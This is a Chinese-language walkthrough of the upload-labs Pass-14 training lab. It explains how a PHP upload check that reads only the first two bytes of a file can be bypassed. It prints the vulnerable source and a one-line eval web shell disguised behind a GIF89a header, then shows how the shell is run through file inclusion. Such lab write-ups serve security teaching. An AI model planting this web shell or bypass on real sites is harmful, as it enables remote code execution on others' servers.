# upload-labs Pass-14 文件头校验绕过

| 项目 | 内容 |
| --- | --- |
| 位置 | Pass-14 |
| 校验 | **只读前 2 个字节**判断类型 |
| 绕过 | 加图片文件头 |

## 一、源码

```php
function getReailFileType($filename){
    $file = fopen($filename, "rb");
    $bin = fread($file, 2);            // ★ 只读 2 字节
    fclose($file);
    $strInfo = @unpack("C2chars", $bin);
    $typeCode = intval($strInfo['chars1'].$strInfo['chars2']);
    switch($typeCode){
        case 255216: $fileType='jpg'; break;   // FF D8
        case 13780:  $fileType='png'; break;   // 89 50
        case 7173:   $fileType='gif'; break;   // 47 49
        default:     $fileType='unknown';
    }
    return $fileType;
}

$file_type = getReailFileType($temp_file);   // 只认前 2 字节
$img_path = UPLOAD_PATH."/".rand().date().".".$file_type;
```

**两个关键：**

1. **只读 2 个字节**——后面写什么都行
2. **后缀由检测结果决定**——检测成 gif 就存成 `.gif`

## 二、绕过

**构造一个"前 2 字节是 GIF 头 + PHP 代码"的文件：**

```
GIF89a<?php @eval($_POST['cmd']); ?>
```

**前两字节 `47 49`（`GI`）→ `7173` → 识别为 `gif` → 保存为 `.gif`。**

## 三、但 `.gif` 不执行

**所以需要配合文件包含：**

```php
include 'uploads/xxx.gif';
```

**`include` 不看后缀，只看内容 → PHP 代码被执行。**

**upload-labs 的 Pass-14 页面本身提供了一个"文件包含"入口，用来验证。**

## 四、一句话

> **只检查前 2 字节 = 只检查"伪装"，不检查"内容"。**
